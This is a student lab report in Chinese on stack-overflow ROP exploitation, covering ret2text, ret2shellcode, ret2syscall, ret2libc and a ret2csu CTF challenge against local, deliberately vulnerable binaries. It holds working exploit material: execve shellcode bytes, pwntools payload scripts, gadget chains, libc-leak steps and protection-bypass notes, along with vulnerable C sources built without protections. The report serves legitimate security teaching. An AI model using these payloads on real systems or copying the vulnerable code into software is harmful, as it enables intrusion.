<div class="cover">
<div class="cover-course">《软件与系统安全》</div>
<div class="cover-title">实验 2A 实验报告</div>
<div class="cover-sub">基于栈溢出的 ROP 利用（Linux / IA-32）</div>
<table class="cover-info">
<tr><td>姓　　名</td><td>潘政跃</td></tr>
<tr><td>学　　号</td><td>292628015059014</td></tr>
<tr><td>实验名称</td><td>实验 2A：栈溢出与 ROP 利用</td></tr>
<tr><td>完成日期</td><td>2026 年 12 月 8 日</td></tr>
<tr><td>代码仓库</td><td>https://github.com/joigy/lab2a.git</td></tr>
</table>
</div>

<div class="toc" markdown="1">

## 目录

- 1　实验概述
- 2　背景知识
- 3　ret2text
- 4　ret2shellcode
- 5　ret2syscall
- 6　ret2libc1
- 7　ret2libc2
- 8　ret2libc3
- 9　扩展题：HITCON 2015 level5（ret2csu）
- 10　总结
- 附录 A　实验环境与复现方法
- 附录 B　源码与利用脚本索引
- 附录 C　Git 提交与仓库说明

</div>

# 1 实验概述

## 1.1 实验目标

本实验围绕 Linux 平台下 IA-32 架构的栈溢出漏洞展开，目标是通过亲手复现 6 种经典的 ROP（Return-Oriented Programming，返回导向编程）利用，深入理解以下内容：

- ELF 可执行文件的结构、加载过程与进程虚拟地址空间的组织方式；
- 现代操作系统与编译器提供的二进制保护机制（RELRO、Canary、ASLR、PIE、NX）及其设计目的；
- IA-32 的函数调用约定、栈帧结构与返回地址劫持的基本原理；
- 在 NX 开启、代码段不可执行的前提下，如何利用代码段中已有的指令片段（gadget）拼装出攻击逻辑；
- 当二进制本身要素不全时，如何借助 libc、GOT/PLT 延迟绑定、信息泄露等手段完成多阶段利用。

## 1.2 作业要求与完成情况

实验要求复现课堂上讲授的 4~5 种 ROP 利用，并从 CTF-wiki 的中级/高级 ROP 题目中任选一题写出不少于 4 页正文的报告。本报告实际完成了全部 6 种课堂案例，并选择了 CTF-wiki 中级 ROP 页面中的经典题目 HITCON 2015 level5（ret2csu）作为扩展题。

| 序号 | 题目 | 核心技术 | 完成情况 |
|---|---|---|---|
| 1 | ret2text | 覆盖返回地址跳转到程序自带的后门函数 | 已完成 |
| 2 | ret2shellcode | 向 rwx 内存写入 shellcode 并跳转执行 | 已完成 |
| 3 | ret2syscall | 用 ROP 布置寄存器，直接发起 execve 系统调用 | 已完成 |
| 4 | ret2libc1 | 构造 system("/bin/sh") 的 cdecl 栈帧 | 已完成 |
| 5 | ret2libc2 | gets 写入 "/bin/sh" 后再次调用 system | 已完成 |
| 6 | ret2libc3 | 泄露 libc 基址后二次劫持控制流 | 已完成 |
| 7 | level5（扩展） | ret2csu：利用 __libc_csu_init 通用 gadget | 已完成 |

## 1.3 实验环境

实验在 Docker 中搭建了与课程要求一致的 32 位 Linux 环境。宿主为 Apple Silicon macOS，Docker Desktop 通过 `linux/386` 镜像和 qemu-i386 用户态模拟提供完整的 i686 用户空间；扩展题 level5 是 64 位程序，单独使用 `linux/amd64` 的 Ubuntu 20.04 容器运行。

<img class="fig" src="images/fig_env_2a.png">
<p class="caption">图 1-1　实验环境：i686 用户空间、glibc 2.31、gcc 9.4.0</p>

靶机均由本报告附带的源码重新编译，编译选项如下（见 `2A/src/Makefile`）：

```makefile
CFLAGS := -m32 -O0 -g -fno-pie -no-pie -fno-stack-protector \
          -fno-builtin -fcf-protection=none -mno-stackrealign -Wall
```

- `-m32`：生成 32 位代码；
- `-fno-pie -no-pie`：关闭 PIE，使代码段、数据段地址固定，便于教学演示与地址计算；
- `-fno-stack-protector`：关闭栈保护，突出栈溢出本身；
- `-z noexecstack` / `-z execstack`：按题目需要控制栈是否可执行；
- `-fcf-protection=none`：去掉 `endbr32`，使反汇编更接近经典教材；
- `-mno-stackrealign`：避免 i386 下 `main` 被强制 16 字节对齐而生成额外的栈对齐 trampoline。

> 说明：在 Ubuntu 的 i386 GCC 中，`main` 默认带有 `force_align_arg_pointer` 属性，函数序言会出现 `lea ecx,[esp+4]; and esp,-16; push [ecx-4]` 这样的对齐代码，并在 `[ebp-4]` 保存原始的 `ecx`。这会使"连续覆盖到返回地址"时破坏 `[ebp-4]`，导致函数尾声 `mov ecx,[ebp-4]; leave; lea esp,[ecx-4]; ret` 崩溃。因此本实验把存在溢出的缓冲区放在独立的 `vuln()` 函数中，`main()` 只负责初始化与调用，从而得到标准、可预测的栈帧。

## 1.4 保护机制检查

使用 pwntools 读取 ELF 头与程序头，得到九个靶机的保护情况：

<img class="fig" src="images/fig_checksec_2a.png">
<p class="caption">图 1-2　checksec：各靶机的保护机制</p>

几点说明：

- `ret2shellcode` 的 NX 显示为 Disabled，是因为编译时使用了 `-z execstack`，`GNU_STACK` 段为 RWE；同时程序在启动时用 `mprotect` 把 `buf2` 所在页显式设为 rwx，符合课堂描述的"存在一块 rwx 内存"的设定。
- `ret2syscall` 的 Canary 显示为 Yes 是静态链接导致的**误报**：静态 libc 中存在 `__stack_chk_fail` 符号，而 checksec 依据符号判断；源码实际以 `-fno-stack-protector` 编译，函数中并没有插入 canary。
- 所有靶机均为 Partial RELRO、非 PIE，符合课堂例题的设定。

## 1.5 代码组织与自动化运行

仓库中与 2A 相关的目录如下：

```text
2A/
├── src/                 # 6 个靶机的 C 源码、shellcode 汇编与 Makefile
├── build/               # 编译产物（由 make 生成）
├── exploit/             # pwntools 利用脚本
├── libc/                # 运行时 libc（glibc 2.31 i386）
├── medium-rop/          # 扩展题 level5 的二进制、源码与 libc
├── logs/                # 真实运行日志
└── gadgets.txt          # ret2syscall 的 gadget 搜索结果
```

由于宿主是 arm64 macOS，无法直接执行 i386 ELF。利用脚本通过 `docker exec -i` 把 stdin/stdout 接到容器内的靶机，pwntools 在宿主编排交互；这样既保留了 pwntools 的 ELF 解析、cyclic、ROP 等能力，又能真实执行 32 位程序：

```python
def start(name):
    return process(["docker", "exec", "-i", "exp2",
                    "/work/2A/build/" + name])
```

所有截图都是脚本真实运行后的终端输出，未经手工修改。

# 2 背景知识

## 2.1 ELF 与虚拟地址空间

32 位 Linux 进程的用户空间为 0~3GB，典型布局自低到高为：ELF 镜像（代码段、数据段、BSS）、堆（brk 向上增长）、共享库映射区（mmap 向下增长）、栈（向下增长），最上方是内核空间。非 PIE 可执行文件的加载基址固定为 0x08048000，因此代码段中的函数地址、全局变量地址在每次运行中都相同；而共享库（libc）的加载基址受 ASLR 影响，每次运行都可能不同。

## 2.2 常见保护机制

| 机制 | 作用 | 本实验中的影响 |
|---|---|---|
| NX / DEP | 数据页不可执行，栈上的 shellcode 无法直接运行 | 迫使攻击者转向 ROP / ret2libc |
| Stack Canary | 在返回地址前插入 cookie，函数返回前校验 | 本实验靶机均关闭，突出溢出本身 |
| ASLR | 随机化栈、堆、共享库的基址 | libc 地址不确定，需要泄露 |
| PIE | 随机化主程序各段的基址 | 本实验关闭，代码地址固定 |
| RELRO | 保护 GOT 表 | 均为 Partial RELRO，GOT 可写 |

## 2.3 IA-32 调用约定与栈帧

IA-32 使用 cdecl 调用约定：参数从右向左压栈，调用者负责清理栈；返回值放在 `eax`。函数序言与尾声如下：

```asm
; 序言
push ebp
mov  ebp, esp
sub  esp, N        ; 为局部变量分配空间

; 尾声
leave              ; mov esp, ebp; pop ebp
ret                ; pop eip
```

一个典型的栈帧如下（低地址在上）：

```text
        +------------------+
        |  局部变量 / 缓冲区 |  <- ebp - 0x6c
        +------------------+
        |  保存的 ebp       |  <- ebp
        +------------------+
        |  返回地址          |  <- ebp + 4
        +------------------+
        |  参数 1            |  <- ebp + 8
        +------------------+
```

当 `gets`、`strcpy` 等函数不检查长度时，超长输入会依次覆盖局部变量、保存的 ebp 与返回地址，从而在函数 `ret` 时劫持控制流。

## 2.4 ROP 的基本思想

NX 使数据段不可执行，但代码段仍然可执行，且其中存在大量以 `ret` 结尾的指令片段（gadget）。攻击者把若干 gadget 的地址与所需数据依次布置在栈上，函数每执行一次 `ret` 就"弹"到下一个 gadget，从而把零散的指令拼接成任意逻辑。这就是"既然数据不能执行，就去代码段找现成指令"的 ROP 思想。

## 2.5 本实验的通用约定

- 六个 32 位靶机的溢出缓冲区都位于 `vuln()` 的 `ebp-0x6c`，因此**覆盖到返回地址的偏移统一为 0x6c + 4 = 0x70 = 112 字节**。这一结论由 `objdump` 中的 `lea eax,[ebp-0x6c]` 与函数尾声直接得到，也在每次利用中被验证。
- 为了让演示进程在 shell 退出后干净结束，payload 末尾通常接 `exit@plt`（或 `exit(0)` 系统调用），而不是让 `ret` 落到非法地址。
- 所有利用都先在本地容器中复现，再记录真实输出。

<img class="fig" src="images/fig_offset.png">
<p class="caption">图 2-1　偏移定位：缓冲区在 ebp-0x6c，返回地址偏移 112</p>

# 3 ret2text

## 3.1 题目条件

`ret2text` 是要素最齐全的情形：程序自身就调用了 `system("/bin/sh")`，攻击者只需把返回地址改成该代码片段的入口。

```c
void secure(void) {
    system("/bin/sh");
}

void vuln(void) {
    char s[100];
    puts("Show me your payload:");
    gets(s);          // 漏洞点
    puts("Bye!");
}
```

保护机制：仅开启 NX，非 PIE、无 Canary、Partial RELRO。

## 3.2 利用过程

关键地址（由 ELF 符号表读出）：

| 符号 | 地址 |
|---|---|
| `secure()` | 0x080491b6 |
| `exit@plt` | 0x08049070 |
| `vuln()` | 0x080491cf |

payload 结构：

```text
'A' * 112 | secure | exit@plt | 0
             ^         ^          ^
             |         |          +-- exit 的参数（0）
             |         +------------- secure 的返回地址
             +----------------------- 覆盖 vuln 的返回地址
```

对应代码：

```python
payload = flat(
    b"A" * 112,
    elf.symbols["secure"],
    elf.plt["exit"],
    0,
)
```

当 `vuln` 执行 `ret` 时，`eip` 被改为 `secure` 的地址，随后执行 `system("/bin/sh")`；`secure` 返回时再进入 `exit(0)`，进程干净退出。

## 3.3 运行结果

<img class="fig" src="images/fig_ret2text.png">
<p class="caption">图 3-1　ret2text：成功获得 shell 并执行 id</p>

## 3.4 小结

ret2text 是最直观的"控制流劫持"：不需要任何 gadget，也不需要泄露地址。它的前提是二进制中存在可直接利用的"后门"代码。现实中这种巧合很少，因此后续题目逐步移除这些要素，迫使攻击者自己构造执行逻辑。

# 4 ret2shellcode

## 4.1 题目条件

与 ret2text 不同，本题没有 `system("/bin/sh")`。但程序主动创建了一块 **rwx** 内存，并把用户输入复制进去：

```c
char buf2[0x100];

static void make_buf2_executable(void) {
    unsigned long page = (unsigned long)buf2 & ~0xfffUL;
    mprotect((void *)page, 0x1000,
             PROT_READ | PROT_WRITE | PROT_EXEC);
}

void vuln(void) {
    char s[100];
    puts("Show me your shellcode:");
    gets(s);                          // 栈溢出
    strncpy(buf2, s, BUF2_SIZE - 1);  // 写入 rwx 缓冲区
}
```

保护机制：编译时使用 `-z execstack`（NX 关闭），且 `buf2` 所在页被 `mprotect` 设为 rwx。段表如下：

<img class="fig" src="images/fig_ret2shellcode_seg.png">
<p class="caption">图 4-1　GNU_STACK 为 RWE，RW 段中的 buf2 在运行时被 mprotect 为 rwx</p>

## 4.2 shellcode 构造

使用 32 位 Linux 的 `execve("/bin/sh", NULL, NULL)`，并附带 `exit(0)` 以便 shell 退出后进程正常结束：

```asm
xor  eax, eax
push eax
push 0x68732f2f        ; "//sh"
push 0x6e69622f        ; "/bin"
mov  ebx, esp
xor  ecx, ecx
xor  edx, edx
mov  al, 0x0b
int  0x80

xor  eax, eax
inc  eax               ; exit
xor  ebx, ebx
int  0x80
```

机器码共 30 字节，且**不含 0x00**：

```text
31c050682f2f7368682f62696e89e331c931d2b00bcd8031c04031dbcd80
```

不含 NUL 很重要：`strncpy` 遇到 NUL 会停止复制，若 shellcode 中含有 `\x00`，写入 `buf2` 的内容会被截断。

## 4.3 payload 与结果

payload = shellcode + 填充到 112 字节 + `buf2` 地址（0x0804c060）。返回地址被覆盖为 `buf2`，`vuln` 返回后直接执行 rwx 页中的 shellcode。

<img class="fig" src="images/fig_ret2shellcode.png">
<p class="caption">图 4-2　ret2shellcode：跳转到 buf2 执行 shellcode</p>

## 4.4 小结与坑点

- 本题的关键不是溢出本身，而是"找到一块可写且可执行的内存"。真实系统中 rwx 页几乎不会存在，因此这种利用在现代程序上很难成立。
- `strncpy` 的 NUL 截断是常见坑：shellcode、返回地址中都不能出现 `\x00`；本题的 `buf2` 地址 0x0804c060 恰好不含 0x00。
- `mprotect` 页对齐必须使用 `& ~0xfff`，否则会失败。

# 5 ret2syscall

## 5.1 题目条件

本题开启了 NX，二进制中**没有** `system` 函数，但数据段中存在 `/bin/sh` 字符串：

```c
char sh[] = "/bin/sh";

void vuln(void) {
    char s[100];
    gets(s);
}
```

既然没有 `system`，就直接发起系统调用。Linux i386 的系统调用约定是：系统调用号放在 `eax`，参数依次放在 `ebx`、`ecx`、`edx`、`esi`、`edi`，然后执行 `int 0x80`。`execve` 的调用号为 11：

```text
eax = 0x0b
ebx = &"/bin/sh"
ecx = 0
edx = 0
int 0x80
```

## 5.2 gadget 搜索

静态编译（`-static`）后，二进制中包含了完整的 libc，gadget 非常丰富：

<img class="fig" src="images/fig_ret2syscall_gadgets.png">
<p class="caption">图 5-1　ret2syscall：可用的寄存器 gadget</p>

本题实际可用的 gadget：

| 用途 | 地址 | 指令 |
|---|---|---|
| 设置 eax | 0x080b0d8a | `pop eax ; ret` |
| 设置 ebx | 0x08049022 | `pop ebx ; ret` |
| 设置 ecx | 0x08054783 | `xor ecx, ecx ; pop ebx ; mov eax, ecx ; pop esi ; pop edi ; pop ebp ; ret` |
| 设置 edx | 0x080508a9 | `xor edx, edx ; pop ebx ; mov eax, edx ; pop esi ; pop edi ; pop ebp ; ret` |
| 系统调用 | 0x0804a3e2 | `int 0x80` |

这里有一个值得说明的细节：在这个静态二进制中**找不到**干净的 `pop ecx ; ret` 与 `pop edx ; ret`（ROPgadget 的结果中只有带 `jmp` 或其它副作用的片段）。因此不能机械地照搬教材里的四段式 gadget，而要"组合"：

- `xor ecx, ecx ; pop ebx ; mov eax, ecx ; ... ; ret`：先把 `ecx` 清零，同时弹入 `ebx`；
- `xor edx, edx ; pop ebx ; mov eax, edx ; ... ; ret`：先把 `edx` 清零，同时弹入 `ebx`。

这两个 gadget 都会把 `eax` 清零、并各弹出 5 个栈元素（`ebx`、`esi`、`edi`、`ebp`）。因此顺序必须是：先清零 `ecx`、`edx` 并设好 `ebx`，最后再用 `pop eax ; ret` 设置 `eax = 0xb`。

## 5.3 栈布局

```text
'A' * 112
zero_ecx_set_ebx | sh | 0 | 0 | 0
zero_edx_set_ebx | sh | 0 | 0 | 0
pop_eax | 0xb
int_0x80
pop_eax | 1          ; execve 返回后 exit(0)
pop_ebx | 0
int_0x80
```

## 5.4 运行结果

<img class="fig" src="images/fig_ret2syscall.png">
<p class="caption">图 5-2　ret2syscall：ROP 拼出 execve，成功获得 shell</p>

## 5.5 小结

- 本题的核心是"要素替代"：没有 `system` 就用系统调用；没有现成参数就用 gadget 布置寄存器。
- 当理想 gadget 缺失时，要学会阅读 gadget 的副作用并组合使用，而不是只依赖 `ROPgadget | grep` 的直觉。
- 静态链接下 checksec 的 Canary 结果可能是符号误报，应结合编译选项和反汇编判断。

# 6 ret2libc1

## 6.1 题目条件

本题开启了 NX，二进制中没有直接可用的 `system("/bin/sh")` 后门，但：

- `secure()` 中调用了 `system()`，只是参数不是 `/bin/sh`；
- rodata 段中存在 `/bin/sh` 字符串（地址 0x0804a008）。

因此可以把返回地址改为 `system@plt`，再按 cdecl 约定在栈上布置参数。

## 6.2 system 的栈帧

`system` 并不知道自己是通过 `call` 还是 `ret` 进入的，它只按 cdecl 约定理解栈：

```text
        +------------------+
        |  system 的返回地址 |  <- 占位（本题填 exit@plt）
        +------------------+
        |  system 的参数     |  <- &"/bin/sh"
        +------------------+
```

当 `vuln` 执行 `ret` 时，`eip` 变为 `system@plt`，`esp` 指向"返回地址"槽；`system` 从 `[esp+4]` 取出参数。因此 payload 为：

```text
'A' * 112 | system@plt | exit@plt | &"/bin/sh" | 0
```

地址：`system@plt = 0x08049060`，`exit@plt = 0x08049070`，`"/bin/sh" = 0x0804a008`。

## 6.3 运行结果

<img class="fig" src="images/fig_ret2libc1.png">
<p class="caption">图 6-1　ret2libc1：构造 system 栈帧获取 shell</p>

## 6.4 小结

ret2libc 的本质是"借用 libc 中现成的函数"，而不是自己写 shellcode。它的前提是二进制中能找到 `system` 的 PLT 项或已解析的地址，以及一个 `"/bin/sh"` 字符串。下一题把 `"/bin/sh"` 删除，考验的是"没有字符串时如何自己造"。

# 7 ret2libc2

## 7.1 题目条件

本题保留了 `system@plt` 与 `gets@plt`，但**删除了二进制中所有 `/bin/sh` 字符串**（已用 `ELF.search(b"/bin/sh")` 验证为空）。因此需要先调用 `gets` 把 `"/bin/sh"` 写入一个可写位置，再调用 `system`。

程序提供了全局可写缓冲区 `buf2`（0x0804c060）。

## 7.2 两次调用与栈平衡

第一次调用 `gets(buf2)` 后，`gets` 会返回到栈上的下一个地址。为了让 `gets` 返回后直接进入 `system`，需要处理它的参数槽：

```text
'A' * 112
gets@plt          ; 返回到 gets
pop ebx ; ret     ; gets 的返回地址：弹掉参数槽，保持栈平衡
buf2              ; gets 的参数（同时被 pop ebx 弹掉）
system@plt        ; 紧接着调用 system
exit@plt          ; system 的返回地址
buf2              ; system 的参数
0                 ; exit 的参数
```

`gets` 的调用约定要求 `[esp+4]` 是目标地址，返回后 `esp` 仍指向参数槽。用 `pop ebx ; ret` 把这个参数槽弹掉，`esp` 就正好落在 `system@plt` 上。

## 7.3 运行结果

<img class="fig" src="images/fig_ret2libc2.png">
<p class="caption">图 7-1　ret2libc2：gets 写入 /bin/sh 后调用 system</p>

## 7.4 小结

本题是"重复 ROP"的入门：一次溢出中串联两个函数调用。关键点是理解每个函数进入时的栈布局，以及如何用 `pop` 类 gadget 做栈平衡。若 `pop ebx` 不存在，也可以用 `add esp, 4 ; ret` 等片段达到同样效果。

# 8 ret2libc3

## 8.1 题目条件

本题把要素删得更彻底：

- 没有 `system`；
- 没有任何 `/bin/sh` 字符串；
- 只有 `gets` 与 `puts`。

但程序给了两次输入机会（`main` 中连续调用两次 `vuln()`），这为"先泄露、再利用"提供了条件。

## 8.2 延迟绑定与 GOT/PLT

动态链接的程序首次调用外部函数时，PLT 会跳到动态链接器解析符号，并把真实地址写入 GOT。因此：

- `puts@plt` 是一段可执行代码，地址固定；
- `puts@got` 中存放 `puts` 在 libc 中的真实地址（首次调用后）。

如果能调用 `puts(puts@got)`，就能把 `puts` 的真实地址打印出来；再减去 `puts` 在 libc 中的偏移，即得到 libc 基址。

## 8.3 第一次溢出：泄露 libc

```text
'A' * 112 | puts@plt | vuln | puts@got
```

`puts` 会把 `puts@got` 处的字节当作字符串输出，直到遇到 NUL。由于小端序下地址的低 4 字节在前，读取前 4 字节即可得到 `puts` 的真实地址。实测：

```text
[+] leak puts     = 0x408a2c40
[+] libc base     = 0x40835000
[+] system        = 0x40876780
```

计算方式：

```python
libc_base = puts_addr - libc.symbols["puts"]
system    = libc_base + libc.symbols["system"]
```

> 关于地址稳定性：本实验在 qemu-i386 用户态下运行，qemu 对 ELF 的加载地址做了确定性映射，因此多次运行的 libc 基址相同。在真实 Linux 主机上 ASLR 会使其每次不同，但利用代码完全一致——泄露的目的正是为了在运行时得到真实基址。

## 8.4 第二次溢出：二次劫持

泄露完成后返回 `vuln`，再次读取 payload。第二次仍然没有 `"/bin/sh"`，所以复用 ret2libc2 的思路：

```text
'A' * 112
gets@plt | pop ebx ; ret | buf2
system   | exit@plt | buf2 | 0
```

随后发送 `"/bin/sh"` 给 `gets`，即可得到 shell。

<img class="fig" src="images/fig_ret2libc3.png">
<p class="caption">图 8-1　ret2libc3：泄露 libc 后二次劫持</p>

## 8.5 关于 libc 版本

本题直接使用了容器内的 libc（glibc 2.31 i386），因此偏移准确。若靶机 libc 未知，可以用 libcSearcher、DynELF、LibcSearcher 等工具根据泄露的函数地址反查版本，或通过泄露多个函数地址建立指纹。课程中提到的这些工具本质上都是在"函数名 + 相对偏移"的特征库中做匹配。

## 8.6 小结

ret2libc3 是 2A 的综合题：它把"信息泄露 + 二次劫持 + 栈平衡"组合在一起。关键点有三个：

1. 选一个已解析的函数（如 `puts`）泄露 GOT；
2. 泄露后要能回到漏洞函数，获得第二次输入机会；
3. 第二次 payload 要考虑栈平衡与 32 位 cdecl 的参数布局。

# 9 扩展题：HITCON 2015 level5（ret2csu）

> 本题选自 CTF-wiki 中级 ROP 页面：`https://ctf-wiki.org/pwn/linux/user-mode/stackoverflow/x86/medium-rop/`。它是 ret2csu 技术的经典例题，也是理解 x86-64 通用 gadget 的最佳入口。

## 9.1 题目条件

题目只提供一个 64 位 ELF 和一次读入：

```c
void vulnerable_function() {
    char buf[128];
    read(STDIN_FILENO, buf, 512);
}

int main(int argc, char** argv) {
    write(STDOUT_FILENO, "Hello, World\n", 13);
    vulnerable_function();
}
```

checksec 结果：非 PIE、NX 开启、无 Canary、Partial RELRO。程序没有 `system`，也没有 `"/bin/sh"`，只有一次 `read` 溢出。溢出偏移为 128 + 8 = 136 字节（`buf[128]` + 保存的 rbp）。

这个题目最"难受"的地方是：二进制很小，**找不到** `pop rdi ; ret`、`pop rsi ; ret`、`pop rdx ; ret` 这些常规 gadget。没有它们，就无法给 `write`、`read`、`system` 传参。

## 9.2 __libc_csu_init 中的通用 gadget

x86-64 的 ELF 在启动时都会执行 `__libc_csu_init`，其中包含一段用于遍历 `.init_array` 的代码。反汇编如下：

<img class="fig" src="images/fig_level5_csu.png">
<p class="caption">图 9-1　level5 的 __libc_csu_init 反汇编</p>

可以提炼出两个 gadget：

```asm
; gadget A: 0x40061a
pop rbx
pop rbp
pop r12
pop r13
pop r14
pop r15
ret

; gadget B: 0x400600
mov  rdx, r13
mov  rsi, r14
mov  edi, r15d
call qword ptr [r12 + rbx*8]
add  rbx, 1
cmp  rbp, rbx
jne  0x400600
add  rsp, 8
pop  rbx
pop  rbp
pop  r12
pop  r13
pop  r14
pop  r15
ret
```

这段 gadget 的精妙之处在于：

- `r13 → rdx`、`r14 → rsi`、`r15d → edi`，恰好覆盖了函数调用的前三个参数；
- `call qword ptr [r12 + rbx*8]` 是**间接调用**，`r12` 必须是"指向函数指针的指针"，而不是函数地址本身；
- 为了让 `cmp rbp, rbx ; jne` 不循环，必须令 `rbx = 0`、`rbp = 1`；
- 调用返回后会执行 `add rsp, 8` 跳过 8 字节，再弹出 6 个寄存器，最后 `ret`。

因此一次完整的调用需要如下栈布局：

```text
gadget A
0            ; rbx = 0
1            ; rbp = 1
&func_ptr    ; r12：指向函数指针（如 write@got）
arg3         ; r13 -> rdx
arg2         ; r14 -> rsi
arg1         ; r15 -> edi
gadget B
padding(8)   ; 对应 add rsp, 8
0            ; pop rbx
0            ; pop rbp
0            ; pop r12
0            ; pop r13
0            ; pop r14
0            ; pop r15
next_addr    ; 下一次跳转
```

## 9.3 第一次调用：泄露 libc

利用 `write(1, write@got, 8)` 泄露 `write` 的真实地址：

- `r12 = write@got`（GOT 中存放的是 libc 中 `write` 的地址，`call [r12]` 等价于调用 `write`）；
- `r13 = 8`（rdx，写入长度）；
- `r14 = write@got`（rsi，缓冲区）；
- `r15 = 1`（edi，文件描述符 stdout）。

payload：

```python
payload1 = flat(
    b"A" * 136,
    csu_pop,          # 0x40061a
    0, 1,             # rbx, rbp
    write_got,        # r12
    8,                # r13 -> rdx
    write_got,        # r14 -> rsi
    1,                # r15 -> edi
    csu_call,         # 0x400600
    0,                # add rsp, 8 的填充
    0, 0, 0, 0, 0, 0, # pop rbx..r15
    main,             # 回到 main，获得第二次 read
)
```

拿到 8 字节泄露后：

```python
write_addr = u64(p.recvn(8))
libc_base  = write_addr - libc.symbols["write"]
```

本题使用容器内的 glibc 2.31（`libc-2.31.so`），实测：

```text
[+] leak write    = 0x7fffff6e8280
[+] libc base     = 0x7fffff5da000
[+] system        = 0x7fffff62c290
[+] /bin/sh       = 0x7fffff78e5bd
```

## 9.4 第二次调用：system("/bin/sh")

一旦得到 libc 基址，就可以使用 libc 中的 `pop rdi ; ret`、`ret` 等 gadget。本题 libc 中：

| gadget / 符号 | 偏移 |
|---|---|
| `pop rdi ; ret` | 0x23b6a |
| `ret` | 0x22679 |
| `system` | 0x52290 |
| `"/bin/sh"` | 0x1b45bd |

第二次 payload：

```python
payload2 = flat(
    b"A" * 136,
    ret,          # 16 字节栈对齐
    pop_rdi,
    binsh,
    system,
    main,         # shell 退出后回到 main，避免崩溃
)
```

这里有两个容易踩的坑：

1. **栈对齐**：x86-64 的 System V ABI 要求函数入口处 `rsp % 16 == 8`（即调用指令执行前 `rsp % 16 == 0`）。直接用 `ret` 跳到 `system` 可能使 `system` 内部的 `movaps` 因未对齐而崩溃，因此在 `pop rdi` 前多放一个 `ret` 作为"对齐垫片"。
2. **csu 的 `add rsp, 8`**：gadget B 在 `call` 返回后会先 `add rsp, 8`，所以 payload 中必须留一个 8 字节填充，否则后续的寄存器弹出会错位。

## 9.5 运行结果

<img class="fig" src="images/fig_level5.png">
<p class="caption">图 9-2　level5：ret2csu 泄露 libc 后 getshell</p>

## 9.6 方法论与思路比较

本题至少有三条可行路线，比较如下：

| 路线 | 思路 | 优点 | 缺点 |
|---|---|---|---|
| ret2csu | 用 `__libc_csu_init` 的通用 gadget 调用 write/read | 不依赖 libc gadget，通用性强 | 栈布局长，细节多，易错位 |
| ret2dlresolve | 伪造重定位表，让动态链接器解析 system | 不需要泄露 libc | 构造复杂，需要理解 ELF 动态链接 |
| 直接找 libc gadget | 先泄露 libc，再用 libc 中的 `pop rdi` | 代码短、直观 | 需要先有一次可用的泄露手段 |

本题选择 ret2csu 的原因正是它"没有 pop rdi 也能调用函数"，非常适合作为中级 ROP 的训练。实际比赛中，如果二进制有 `pop rdi`，直接用 libc gadget 会更简单；如果没有，ret2csu 就是最标准的解法。

从调试过程看，ret2csu 的难点不在原理，而在**栈布局的精确性**：多一个或少一个 8 字节，都会导致 `r12` 指向错误位置或 `ret` 落到非法地址。建议在纸上画出"gadget A → 6 个 pop → gadget B → call → add rsp,8 → 6 个 pop → ret"的完整栈图，再逐项填入。

## 9.7 本题小结

- ret2csu 是 x86-64 下"没有参数 gadget 时如何调用函数"的通用答案；
- 记住 `r12` 是二级指针、`rbx=0/rbp=1` 是循环出口；
- 泄露阶段优先选 `write` 而不是 `puts`，因为 `write` 可以精确控制输出长度，不受 NUL 截断影响；
- 栈对齐是 64 位 ROP 的高频崩溃原因。

# 10 总结

## 10.1 六种利用的对比

| 题目 | 二进制要素 | 需要的 gadget / 手段 | 关键难点 |
|---|---|---|---|
| ret2text | 自带后门 | 无 | 偏移计算 |
| ret2shellcode | rwx 内存 | shellcode | 无 NUL、页权限 |
| ret2syscall | `/bin/sh`、静态链接 | 寄存器 gadget + `int 0x80` | gadget 组合与副作用 |
| ret2libc1 | system@plt、`/bin/sh` | 无 | cdecl 栈帧布局 |
| ret2libc2 | system@plt、gets@plt | `pop ebx ; ret` | 两次调用与栈平衡 |
| ret2libc3 | puts/gets | 泄露 + 二次劫持 | GOT/PLT、libc 基址 |
| level5 | 仅 read | ret2csu + libc gadget | 64 位栈布局与对齐 |

## 10.2 防护机制与绕过

- NX：用 ROP / ret2libc 代替 shellcode；
- ASLR：通过 GOT 泄露、unsorted bin 泄露等手段先拿到基址；
- PIE：泄露代码段地址或利用部分覆盖；
- Canary：泄露 canary、改写 TLS 中的 canary 副本，或寻找不触发 canary 的溢出路径；
- RELRO：Full RELRO 下 GOT 只读，需要改打 `__free_hook`、`__malloc_hook`、`exit_funcs` 等。

## 10.3 排错清单

1. 偏移不对：用 `cyclic` + 崩溃地址验证，或用 `objdump` 看 `lea` 的目标。
2. 栈不对齐：32 位下注意 `and esp, -16` 的 trampoline；64 位下注意 `ret` 垫片。
3. payload 被截断：`gets`/`strcpy` 怕 NUL，`scanf` 怕空白，`read` 最安全。
4. 地址写错：区分函数地址、PLT 地址、GOT 地址、GOT 中存放的地址。
5. 进程崩溃但 shell 已拿到：多半是 payload 末尾没有合法的返回地址，补 `exit@plt` 或 `main`。
6. libc 版本不匹配：用 `ldd`、`strings` 或泄露多个符号确认版本。

## 10.4 Best Practice

- 先 `checksec`，再 `file`/`readelf`，最后 `objdump`/反编译，形成固定的分析顺序；
- 每个 payload 都画出栈图，标注每个 dword 的归属；
- 利用脚本参数化（符号从 ELF 读取，不硬编码地址），便于换环境复现；
- 保留真实运行日志，报告中的每个结论都能被脚本复现；
- 遇到 gadget 缺失时，先看 gadget 的副作用，再考虑组合或换路线。

# 附录 A　实验环境与复现方法

## A.1 容器

```bash
# 32 位环境
docker run -d --name exp2 --platform linux/386 \
  -v "$PWD/lab2a:/work" i386/ubuntu:20.04 sleep infinity

# 64 位环境（扩展题）
docker run -d --name exp64 --platform linux/amd64 \
  -v "$PWD/lab2a:/work" ubuntu:20.04 sleep infinity
```

## A.2 编译与运行

```bash
docker exec exp2 bash -lc 'cd /work/2A/src && make'
cd 2A/exploit
AUTO=1 python3 ret2text.py
```

`AUTO=1` 时脚本会发送 `id` 并打印结果；不加该变量则进入 `p.interactive()`，可手工交互，便于录制演示视频。

## A.3 依赖

- Python 3.12 + pwntools；
- Docker Desktop（linux/386、linux/amd64）；
- gcc 9.4.0（i386）、glibc 2.31；
- ROPgadget（pwntools 自带）。

# 附录 B　源码与利用脚本索引

| 文件 | 说明 |
|---|---|
| `2A/src/ret2text/ret2text.c` | ret2text 靶机 |
| `2A/src/ret2shellcode/ret2shellcode.c` | ret2shellcode 靶机 |
| `2A/src/ret2syscall/ret2syscall.c` | ret2syscall 靶机 |
| `2A/src/ret2libc1/ret2libc1.c` | ret2libc1 靶机 |
| `2A/src/ret2libc2/ret2libc2.c` | ret2libc2 靶机 |
| `2A/src/ret2libc3/ret2libc3.c` | ret2libc3 靶机 |
| `2A/src/shellcode/shell_execve.s` | 32 位 execve shellcode |
